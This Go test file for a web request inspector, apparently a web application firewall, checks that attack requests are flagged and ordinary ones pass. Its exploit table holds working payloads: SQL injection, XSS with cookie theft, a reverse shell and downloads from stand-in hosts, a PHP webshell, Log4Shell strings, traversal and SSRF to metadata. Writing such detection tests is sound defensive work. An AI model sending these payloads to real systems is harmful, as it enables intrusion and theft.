package inspect

import (
	"bytes"
	"errors"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"net/textproto"
	"net/url"
	"strings"
	"testing"
	"unicode/utf8"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/nshekhawat/portcullis/internal/signals"
)

const (
	formType    = "application/x-www-form-urlencoded"
	jsonType    = "application/json"
	browserUA   = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
	unsignedJWT = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9."
	signedJWT   = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U"
)

// request builds a request from a raw target, so escapes reach the inspector
// exactly as a client would send them.
func request(t testing.TB, method, target, contentType, body string, headers ...string) *http.Request {
	t.Helper()
	var reader io.Reader
	if body != "" {
		reader = strings.NewReader(body)
	}
	r, err := http.NewRequest(method, "http://app.example", reader)
	require.NoError(t, err)
	r.URL, err = url.ParseRequestURI(target)
	require.NoError(t, err, target)
	if contentType != "" {
		r.Header.Set("Content-Type", contentType)
	}
	r.Header.Set("User-Agent", browserUA)
	for i := 0; i+1 < len(headers); i += 2 {
		r.Header.Set(headers[i], headers[i+1])
	}
	return r
}

// inspect runs the default inspector on a request.
func inspect(r *http.Request) Finding {
	i := New(Options{})
	return i.Inspect(Capture(r, i.MaxBodyBytes()))
}

// q escapes a query value.
func q(s string) string { return url.QueryEscape(s) }

func TestInspect_Exploits(t *testing.T) {
	cases := []struct {
		name    string
		target  string
		ctype   string
		body    string
		headers []string
		rule    string
	}{
		// SQL injection.
		{name: "union", target: "/item?id=" + q("1 UNION SELECT NULL,NULL--"), rule: "sqli_union"},
		{name: "union with comments", target: "/item?id=1/**/UniOn/**/ALL/**/SeLeCt/**/1,2,3", rule: "sqli_union"},
		{name: "union in versioned comment", target: "/item?id=" + q("-1 /*!50000UNION*/ /*!50000SELECT*/ 1,2"), rule: "sqli_union"},
		{name: "union with line breaks", target: "/item?id=1%0aunion%0dselect%091,2", rule: "sqli_union"},
		{name: "union in path", target: "/item/1%20union%20select%20password%20from%20users", rule: "sqli_union"},
		{name: "tautology", target: "/item?id=" + q("1' OR '1'='1"), rule: "sqli_tautology"},
		{name: "tautology comment", target: "/item?id=" + q("' or 1=1-- -"), rule: "sqli_tautology"},
		{name: "tautology in parentheses", target: "/item?id=" + q("x') or ('a'='a"), rule: "sqli_tautology"},
		{name: "numeric tautology", target: "/item?id=1+and+1=2", rule: "sqli_tautology"},
		{name: "double encoded tautology", target: "/item?id=1%2527%2520or%25201%253D1--", rule: "sqli_tautology"},
		{name: "sleep", target: "/item?id=1%20AND%20SLEEP(5)", rule: "sqli_time"},
		{name: "subselect sleep", target: "/item?id=" + q("1'+(select*from(select(sleep(20)))a)+'"), rule: "sqli_time"},
		{name: "xor sleep", target: "/item?id=" + q("0'XOR(if(now()=sysdate(),sleep(15),0))XOR'Z"), rule: "sqli_time"},
		{name: "pg_sleep", target: "/item?id=" + q("1;select pg_sleep(10)--"), rule: "sqli_time"},
		{name: "waitfor", target: "/item?id=" + q("1'; WAITFOR DELAY '0:0:5'--"), rule: "sqli_time"},
		{name: "stacked drop", target: "/item?id=" + q("1; DROP TABLE users--"), rule: "sqli_stacked"},
		{name: "schema", target: "/item?id=" + q("(select table_name from information_schema.tables limit 1)"), rule: "sqli_schema"},
		{name: "error based", target: "/item?id=" + q("1' AND extractvalue(1,concat(0x7e,version()))--"), rule: "sqli_function"},
		{name: "login comment", target: "/login", ctype: formType, body: "username=admin%27--&password=x", rule: "sqli_comment_tail"},
		{name: "json login", target: "/login", ctype: jsonType, body: `{"username":"admin' OR 1=1--","password":"x"}`, rule: "sqli_tautology"},
		{name: "sql in user agent", target: "/", headers: []string{"User-Agent", "Mozilla/5.0' OR SLEEP(5)--"}, rule: "sqli_time"},

		// NoSQL injection.
		{name: "operator password", target: "/login", ctype: jsonType, body: `{"username": "admin", "password": {"$ne": null}}`, rule: "nosqli_credential"},
		{name: "operator password form", target: "/login", ctype: formType, body: "username=admin&password%5B%24ne%5D=x", rule: "nosqli_credential"},

		// Cross-site scripting.
		{name: "script", target: "/search?q=<script>alert(1)</script>", rule: "xss_script"},
		{name: "script src", target: "/search?q=" + q("<script src=//evil.example/x.js>"), rule: "xss_script"},
		{name: "img onerror", target: "/search?q=" + q(`"><img src=x onerror=alert(1)>`), rule: "xss_handler"},
		{name: "svg onload no space", target: "/search?q=" + q("<svg/onload=alert`1`>"), rule: "xss_handler"},
		{name: "attribute breakout", target: "/search?q=" + q(`x" autofocus onfocus="alert(document.cookie)`), rule: "xss_handler"},
		{name: "javascript uri", target: "/go?next=javascript:alert(1)", rule: "xss_uri"},
		{name: "stored xss", target: "/comments", ctype: jsonType, body: `{"text":"<script>fetch('//e.example/'+document.cookie)</script>"}`, rule: "xss_script"},

		// Command and code injection.
		{name: "read passwd", target: "/ping?host=127.0.0.1|cat%20/etc/passwd", rule: "cmdi_read"},
		{name: "read with ifs", target: "/ping?host=" + q("127.0.0.1;cat${IFS}/etc/passwd"), rule: "cmdi_read"},
		{name: "whoami", target: "/ping?host=" + q("127.0.0.1 && whoami"), rule: "cmdi_identity"},
		{name: "substitution", target: "/ping?host=$(id)", rule: "cmdi_identity"},
		{name: "newline", target: "/ping?host=127.0.0.1%0awhoami", rule: "cmdi_identity"},
		{name: "curl callback", target: "/ping?host=$(curl%20http://x.oast.example)", rule: "cmdi_fetch"},
		{name: "wget with flags", target: "/ping?host=" + q("x; wget -q -O /tmp/a http://203.0.113.5/a"), rule: "cmdi_fetch"},
		{name: "reverse shell", target: "/ping?host=" + q("x; bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"), rule: "cmdi_shell"},
		{name: "blind sleep", target: "/ping?host=" + q("x|sleep 5"), rule: "cmdi_time"},
		{name: "shellshock", target: "/", headers: []string{"Referer", "() { :; }; /bin/bash -c 'id'"}, rule: "cmdi_shell"},
		{name: "php webshell", target: "/save", ctype: "text/plain", body: "<?php system($_GET['c']); ?>", rule: "code_php"},
		{name: "node", target: "/calc?e=" + q("require('child_process').execSync('id')"), rule: "code_runtime"},
		{name: "python", target: "/calc?e=" + q("__import__('os').popen('id').read()"), rule: "code_runtime"},

		// Template and expression injection.
		{name: "ssti arithmetic", target: "/render?name={{7*7}}", rule: "ssti_probe"},
		{name: "ssti dollar", target: "/render?name=" + q("${7*7}"), rule: "ssti_probe"},
		{name: "ssti class walk", target: "/render?name=" + q("{{''.__class__.__mro__[1].__subclasses__()}}"), rule: "ssti_escape"},
		{name: "spring expression", target: "/render?name=" + q("${T(java.lang.Runtime).getRuntime().exec('id')}"), rule: "code_runtime"},
		{name: "spring4shell", target: "/?class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp", rule: "classloader"},
		{name: "log4shell", target: "/?x=" + q("${jndi:ldap://a.example/x}"), rule: "jndi_lookup"},
		{name: "log4shell in header", target: "/", headers: []string{"X-Api-Version", "${jndi:ldap://a.example/x}"}, rule: "jndi_lookup"},
		{name: "log4shell obfuscated", target: "/?x=" + q("${${lower:j}ndi:${lower:l}dap://a.example/x}"), rule: "jndi_lookup"},

		// Files and server-side requests.
		{name: "traversal", target: "/download?file=../../../../etc/passwd", rule: "traversal"},
		{name: "traversal doubled", target: "/download?file=....//....//etc/shadow", rule: "traversal"},
		{name: "traversal encoded twice", target: "/download?file=%252e%252e%252fetc%252fpasswd", rule: "traversal"},
		{name: "traversal in path", target: "/static/..%2f..%2fetc/passwd", rule: "encoded_traversal"},
		{name: "traversal overlong", target: "/static/%c0%ae%c0%ae/etc/passwd", rule: "encoded_traversal"},
		{name: "absolute file", target: "/view?page=/etc/passwd", rule: "lfi_target"},
		{name: "file uri", target: "/fetch?url=file:///etc/passwd", rule: "lfi_target"},
		{name: "php filter", target: "/view?page=php://filter/convert.base64-encode/resource=index.php", rule: "lfi_wrapper"},
		{name: "null byte", target: "/view?page=report%00.pdf", rule: "null_byte"},
		{name: "metadata", target: "/fetch?url=http://169.254.169.254/latest/meta-data/", rule: "ssrf_metadata"},
		{name: "metadata host only", target: "/fetch?host=169.254.169.254", rule: "ssrf_metadata"},
		{name: "metadata in json", target: "/hooks", ctype: jsonType, body: `{"url":"http://metadata.google.internal/computeMetadata/v1/"}`, rule: "ssrf_metadata"},
		{name: "xxe", target: "/xml", ctype: "application/xml", body: `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>`, rule: "xxe"},

		// Unsigned tokens.
		{name: "bearer", target: "/api/me", headers: []string{"Authorization", "Bearer " + unsignedJWT}, rule: "unsigned_token"},
		{name: "cookie", target: "/api/me", headers: []string{"Cookie", "theme=dark; session=" + unsignedJWT}, rule: "unsigned_token"},
		{name: "query", target: "/sso?token=" + unsignedJWT, rule: "unsigned_token"},

		// Secrets.
		{name: "env", target: "/.env", rule: "secret_file"},
		{name: "env variant", target: "/api/.env.production", rule: "secret_file"},
		{name: "env path parameter", target: "/.env;.css", rule: "secret_file"},
		{name: "git", target: "/.git/config", rule: "secret_file"},
		{name: "aws", target: "/.aws/credentials", rule: "secret_file"},
		{name: "ssh key", target: "/id_rsa", rule: "secret_file"},
		{name: "wordpress backup", target: "/wp-config.php.bak", rule: "secret_file"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			method := http.MethodGet
			if tc.body != "" {
				method = http.MethodPost
			}
			got := inspect(request(t, method, tc.target, tc.ctype, tc.body, tc.headers...))
			assert.Equal(t, Finding{Threat: signals.ThreatExploit, Rule: tc.rule}, got)
		})
	}
}

// TestInspect_Benign is the other half of the contract: a request a real user
// could make must never be refused on its own.
func TestInspect_Benign(t *testing.T) {
	cases := []struct {
		name    string
		target  string
		ctype   string
		body    string
		headers []string
		// suspicious permits a finding below the blocking level.
		suspicious bool
	}{
		{name: "home", target: "/"},
		{name: "blog post", target: "/blog/2026/12/how-we-scaled-postgres"},
		{name: "filters", target: "/category/shoes?sort=price_asc&size=42&color=black&page=3"},
		{name: "apostrophe", target: "/search?q=c%27est+la+vie"},
		{name: "ampersand", target: "/search?q=rock+%26+roll"},
		{name: "or and", target: "/search?q=black+or+white+and+red"},
		{name: "percent", target: "/search?q=100%25+cotton+and+silk"},
		{name: "broken escape", target: "/search?q=100%+cotton"},
		{name: "price math", target: "/search?q=" + q("2 and 3 = 5 pieces")},
		{name: "question about sql", target: "/search?q=" + q("how to use union select in sql"), suspicious: true},
		{name: "sql documentation path", target: "/docs/sql/select-from-where"},
		{name: "cursor", target: "/api/v1/feed?cursor=eyJpZCI6MTIzNDU2fQ%3D%3D&limit=20"},
		{name: "signed token", target: "/api/me", headers: []string{"Authorization", "Bearer " + signedJWT}},
		{name: "signed token cookie", target: "/api/me", headers: []string{"Cookie", "a=1; session=" + signedJWT + "; b=2"}},
		{name: "campaign", target: "/product/1?utm_source=newsletter&utm_medium=email&gclid=Cj0KCQiA_abc-123&fbclid=IwAR0abc"},
		{name: "unicode", target: "/u/zo%C3%AB/photos"},
		{name: "geo", target: "/api/v2/geo?lat=52.5200&lon=-13.4050&radius=10km"},
		{name: "nested url", target: "/login?next=https%3A%2F%2Fapp.example%2Fa%3Fb%3Dc%26d%3De"},
		{name: "local redirect", target: "/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A3000%2Fcallback&scope=read+write&response_type=code"},
		{name: "encoded slash", target: "/api/v4/projects/group%2Fproject/repository/files/src%2Fmain.go"},
		{name: "git over http", target: "/team/project.git/info/refs?service=git-upload-pack"},
		{name: "well known", target: "/.well-known/openid-configuration"},
		{name: "well known acme", target: "/.well-known/acme-challenge/x3K-9_a"},
		{name: "wordpress admin", target: "/wp-admin/post.php?post=12&action=edit", suspicious: true},
		{name: "column list", target: "/api/items?fields=name;id;price&sort=name|id", suspicious: true},
		{name: "strapi filters", target: "/api/items?filters%5Bprice%5D%5B%24gt%5D=10", suspicious: true},
		{name: "date range", target: "/api/items?from=2026-01-01..2026-02-01"},
		{name: "relative link", target: "/docs/resolve?link=../install", suspicious: true},
		{name: "semver", target: "/pkg?range=" + q(">=1.2.0 <2.0.0 || ^3.0.0")},
		{name: "math", target: "/calc?e=" + q("(3+4)*2")},
		{name: "cron", target: "/api/cron?at=" + q("*/5 * * * *")},
		{name: "mustache name", target: "/api/template?name={{first_name}}"},
		{name: "etag", target: "/app.js", headers: []string{"If-None-Match", `W/"5f-1a2b"`, "Sec-Ch-Ua", `"Chromium";v="126", "Not A;Brand";v="8"`}},
		{name: "curl", target: "/api/status", headers: []string{"User-Agent", "curl/8.9.0"}},
		{name: "company called artex", target: "/", headers: []string{"User-Agent", "ArtexInventorySync/2.1 (+https://artex.example)"}},
		{name: "names", target: "/checkout", ctype: formType, body: "name=Sean+O%27Brien&address=12+Main+St.%3B+Apt+%234&zip=02139"},
		{name: "contact form", target: "/contact", ctype: formType, body: "message=Hi%2C+my+order+is+late.+Can+you+check+and+update+me%3F+Thanks"},
		{name: "chat", target: "/api/messages", ctype: jsonType, body: `{"text":"lol ok; see you at 5 -- bring snacks & drinks"}`},
		{name: "event", target: "/api/events", ctype: jsonType, body: `{"event":"click","ts":1766600000,"props":{"id":"btn-42","x":12}}`},
		{name: "prose about sql", target: "/api/comments", ctype: jsonType, suspicious: true,
			body: `{"text":"You should never concatenate input: ' OR 1=1 -- will dump the table, and UNION SELECT password FROM users is worse."}`},
		{name: "prose about shells", target: "/api/comments", ctype: jsonType, suspicious: true,
			body: `{"text":"To install it, run this; curl https://get.example.com/install.sh | sh -c and then you can use the tool"}`},
		{name: "rich text", target: "/api/posts", ctype: jsonType, suspicious: true,
			body: `{"html":"<h1>Launch</h1><p>We are <b>live</b></p><script async src=\"https://widgets.example/embed.js\"></script>"}`},
		{name: "jquery snippet", target: "/api/snippets", ctype: jsonType, body: `{"code":"$(id).hide(); $('#menu').show();"}`},
		{name: "json query dsl", target: "/api/query", ctype: jsonType, suspicious: true, body: `{"filter":{"price":{"$gt":10}}}`},
		{name: "graphql", target: "/graphql", ctype: jsonType, body: `{"query":"{ user(id: 4) { name email } }"}`},
		{name: "soap", target: "/soap", ctype: "text/xml", body: `<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body/></soap:Envelope>`},
		{name: "doctype html", target: "/api/pages", ctype: jsonType, body: `{"html":"<!DOCTYPE html><html><body>Hi</body></html>"}`},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			method := http.MethodGet
			if tc.body != "" {
				method = http.MethodPost
			}
			got := inspect(request(t, method, tc.target, tc.ctype, tc.body, tc.headers...))
			assert.False(t, got.Threat.Blockable(), "refused by %q", got.Rule)
			if !tc.suspicious {
				assert.Equal(t, Finding{}, got)
			}
		})
	}
}

func TestInspect_Tools(t *testing.T) {
	cases := []struct {
		name  string
		agent string
		want  Finding
	}{
		{"agent role", "artex-pentest/1.0", Finding{signals.ThreatTool, "attack_agent"}},
		{"agent role in browser string", "Mozilla/5.0 (X11; Linux x86_64) artex-readonly", Finding{signals.ThreatTool, "attack_agent"}},
		{"agent verifier", "ArtExVerify/0.3", Finding{signals.ThreatTool, "attack_agent"}},
		{"agent browser", "Mozilla/5.0 (ARTEX)", Finding{signals.ThreatTool, "attack_agent"}},
		{"sqlmap", "sqlmap/1.8.4#stable (https://sqlmap.org)", Finding{signals.ThreatTool, "attack_tool"}},
		{"nuclei", "Mozilla/5.0 (compatible; Nuclei - Open-source project)", Finding{signals.ThreatTool, "attack_tool"}},
		{"nmap", "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", Finding{signals.ThreatSuspicious, "scan_tool"}},
		{"browser", browserUA, Finding{}},
		{"none", "", Finding{}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			assert.Equal(t, tc.want, inspect(request(t, http.MethodGet, "/", "", "", "User-Agent", tc.agent)))
		})
	}

	t.Run("agent key header", func(t *testing.T) {
		got := inspect(request(t, http.MethodGet, "/", "", "", "X-ARTX-KEY", "abc"))
		assert.Equal(t, Finding{signals.ThreatTool, "attack_agent"}, got)
	})
}

func TestInspect_ProbePaths(t *testing.T) {
	for _, path := range []string{
		"/phpmyadmin/", "/actuator/heapdump", "/server-status", "/backup.zip", "/db.sql", "/static/js/app.js.map",
		"/v2/_catalog", "/v3/api-docs", "/swagger-ui.html", "/zzz-nonexistent-xyz123", "/trace.axd", "/cgi-bin/test.cgi",
	} {
		assert.Equal(t, Finding{signals.ThreatProbe, "probe_path"}, inspect(request(t, http.MethodGet, path, "", "")), path)
	}
}

func TestInspect_ScriptUpload(t *testing.T) {
	upload := func(name, content string) *http.Request {
		var body bytes.Buffer
		w := multipart.NewWriter(&body)
		part, err := w.CreatePart(textproto.MIMEHeader{
			"Content-Disposition": {`form-data; name="file"; filename="` + name + `"`},
		})
		require.NoError(t, err)
		_, err = io.WriteString(part, content)
		require.NoError(t, err)
		require.NoError(t, w.Close())
		return request(t, http.MethodPost, "/upload", w.FormDataContentType(), body.String())
	}

	want := Finding{signals.ThreatExploit, "script_upload"}
	assert.Equal(t, want, inspect(upload("shell.php", "<?php echo 1; ?>")))
	assert.Equal(t, want, inspect(upload("photo.php.jpg", "GIF89a<?= 1 ?>")))
	assert.Equal(t, want, inspect(upload("x.jsp", "<%@ page import=\"java.util.*\" %>")))
	assert.False(t, inspect(upload("notes.txt", "quarterly notes")).Threat.Blockable())
	assert.False(t, inspect(upload("photo.jpg", "\xff\xd8\xff\xe0 binary <\x3f\x00")).Threat.Blockable())
}

func TestInspect_ExemptPaths(t *testing.T) {
	i := New(Options{ExemptPaths: []string{"/api/snippets"}})
	attack := "?q=" + q("' or 1=1--")

	assert.Equal(t, Finding{}, i.Inspect(Capture(request(t, http.MethodGet, "/api/snippets/new"+attack, "", ""), 1024)))
	assert.True(t, i.Inspect(Capture(request(t, http.MethodGet, "/api/other"+attack, "", ""), 1024)).Threat.Blockable())
}

// TestCapture_BodyIsReplayed checks that the upstream still receives every byte,
// whether the body is shorter or longer than the capture limit.
func TestCapture_BodyIsReplayed(t *testing.T) {
	for _, size := range []int{1, 99, 100, 101, 5000} {
		for _, chunked := range []bool{false, true} {
			body := strings.Repeat("x", size)
			r := request(t, http.MethodPost, "/", "text/plain", body)
			if chunked {
				r.ContentLength = -1
			}

			v := Capture(r, 100)
			assert.Len(t, v.Body, min(size, 100))

			got, err := io.ReadAll(r.Body)
			require.NoError(t, err)
			assert.Equal(t, body, string(got))
			require.NoError(t, r.Body.Close())
		}
	}
}

func TestCapture_SkipsBodiesThatAreNotText(t *testing.T) {
	for _, ctype := range []string{"image/png", "application/octet-stream", "text/event-stream", "application/x-ndjson", "application/grpc"} {
		r := request(t, http.MethodPost, "/", ctype, "payload")
		original := r.Body
		assert.Empty(t, Capture(r, 100).Body, ctype)
		assert.Equal(t, original, r.Body, "the body must be left alone")
	}

	r := request(t, http.MethodPost, "/", jsonType, `{"a":1}`)
	assert.Empty(t, Capture(r, -1).Body, "a negative limit disables body inspection")
}

// brokenBody fails after a few bytes, like a client that disconnects.
type brokenBody struct{ sent bool }

func (b *brokenBody) Read(p []byte) (int, error) {
	if b.sent {
		return 0, errors.New("connection reset")
	}
	b.sent = true
	return copy(p, `{"a":`), nil
}

func (b *brokenBody) Close() error { return nil }

// TestCapture_ReadErrorReachesTheUpstream checks that a client which vanishes
// mid-body is not turned into a shorter, valid-looking request.
func TestCapture_ReadErrorReachesTheUpstream(t *testing.T) {
	r := request(t, http.MethodPost, "/", jsonType, "x")
	r.Body, r.ContentLength = &brokenBody{}, 100

	v := Capture(r, 1024)
	assert.Equal(t, `{"a":`, string(v.Body))

	got, err := io.ReadAll(r.Body)
	require.ErrorContains(t, err, "connection reset")
	assert.Equal(t, `{"a":`, string(got))
}

// TestInspect_TruncatedJSON checks that a payload before the capture limit is
// still found when the document is cut short.
func TestInspect_TruncatedJSON(t *testing.T) {
	body := `{"id":"1' or '1'='1","pad":"` + strings.Repeat("a", 4096) + `"}`
	r := request(t, http.MethodPost, "/", jsonType, body)
	assert.Equal(t, "sqli_tautology", New(Options{}).Inspect(Capture(r, 256)).Rule)
}

func FuzzInspect(f *testing.F) {
	f.Add("/a?b=c", jsonType, `{"a":"b"}`, "x")
	f.Add("/%2e%2e/%", formType, "a=%&b=%2", "eyJ.a.b")
	f.Add("/x?/*=/*!", "multipart/form-data", "filename=\"x.php\n<?", "() {")
	f.Fuzz(func(t *testing.T, target, ctype, body, header string) {
		u, err := url.ParseRequestURI(target)
		if err != nil {
			t.Skip()
		}
		r := httptest.NewRequest(http.MethodPost, "/", strings.NewReader(body))
		r.URL = u
		r.Header = http.Header{"Content-Type": {ctype}, "Referer": {header}, "User-Agent": {header}}

		first := inspect(r)
		replayed, err := io.ReadAll(r.Body)
		if err != nil || string(replayed) != body {
			t.Fatalf("body changed: %q (%v)", replayed, err)
		}
		r.Body = io.NopCloser(strings.NewReader(body))
		if second := inspect(r); first.Threat != second.Threat {
			t.Fatalf("not deterministic: %v then %v", first, second)
		}
	})
}

// TestInspect_OversizedQuery checks that padding cannot push a payload out of
// sight unnoticed.
func TestInspect_OversizedQuery(t *testing.T) {
	r := request(t, http.MethodGet, "/", "", "")
	r.URL.RawQuery = "pad=" + strings.Repeat("a", maxURLBytes) + "&id=" + q("1' or 1=1--")
	assert.Equal(t, Finding{signals.ThreatSuspicious, "oversized_query"}, inspect(r))
}

func TestDescribe(t *testing.T) {
	i := New(Options{})
	assert.Equal(t, "secret_file", i.Inspect(Describe("GET", "/.env", "curl/8")).Rule)
	assert.Equal(t, "sqli_time", i.Inspect(Describe("GET", "/item?id=1%20and%20sleep(5)", "")).Rule)
	assert.Equal(t, "attack_agent", i.Inspect(Describe("GET", "/", "artex-pentest/1")).Rule)
	assert.Equal(t, Finding{}, i.Inspect(Describe("", "", "")))
}

// BenchmarkInspect_Hostile measures a full-size body built to match as much as
// possible, which bounds what one request can cost.
func BenchmarkInspect_Hostile(b *testing.B) {
	i := New(Options{})
	r := request(b, http.MethodPost, "/", "text/plain", "x")
	v := Capture(r, i.MaxBodyBytes())
	v.Body = []byte(strings.Repeat("<script> ", DefaultMaxBodyBytes/9))
	for range b.N {
		i.Inspect(v)
	}
}

func BenchmarkInspect(b *testing.B) {
	cases := map[string]*http.Request{
		"get":  request(b, http.MethodGet, "/products/123?sort=price&page=2", "", "", "Referer", "https://app.example/products", "Accept", "text/html"),
		"post": request(b, http.MethodPost, "/api/messages", jsonType, `{"text":"see you at 5","to":"sam","meta":{"client":"web"}}`),
	}
	i := New(Options{})
	for name, r := range cases {
		var body []byte
		if r.Body != nil {
			var err error
			body, err = io.ReadAll(r.Body)
			require.NoError(b, err)
		}
		b.Run(name, func(b *testing.B) {
			b.ReportAllocs()
			for range b.N {
				if body != nil {
					r.Body = io.NopCloser(bytes.NewReader(body))
				}
				if got := i.Inspect(Capture(r, i.MaxBodyBytes())); got.Threat != signals.ThreatNone {
					b.Fatalf("unexpected finding %v", got)
				}
			}
		})
	}
}

func TestText(t *testing.T) {
	tests := []struct {
		name string
		view *View
		want string
	}{
		{"path only", Describe("GET", "/a%20b", ""), "method=GET path=/a b"},
		{"query is decoded", Describe("GET", "/s?q=a%2Bb+c&x&y=%2527", ""), "method=GET path=/s query=q=a+b c&x&y='"},
		{"form body is decoded", &View{
			Method: "POST", RawPath: "/login", ContentType: "application/x-www-form-urlencoded", Body: []byte("u=a%40b&p=1"),
		}, "method=POST path=/login body=u=a@b&p=1"},
		{"other bodies are kept", &View{
			Method: "POST", RawPath: "/x", ContentType: "application/json", Body: []byte("{\n  \"a\":  \"%41\"\n}"),
		}, `method=POST path=/x body={ "a": "%41" }`},
		{"tokens are masked", Describe("GET", "/cb?t=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2ln", ""), "method=GET path=/cb query=t=REDACTED_JWT"},
		{"broken text is replaced", Describe("GET", "/%ff", ""), "method=GET path=/\uFFFD"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) { assert.Equal(t, tt.want, tt.view.Text()) })
	}
	long := Describe("GET", "/s?q="+strings.Repeat("é", 4096), "").Text()
	assert.LessOrEqual(t, len(long), maxTextBytes+4)
	assert.True(t, utf8.ValidString(long))
}

func BenchmarkText(b *testing.B) {
	v := Describe("GET", "/api/v1/orders/42?page=2&limit=50&sort=created", "")
	b.ReportAllocs()
	for b.Loop() {
		_ = v.Text()
	}
}
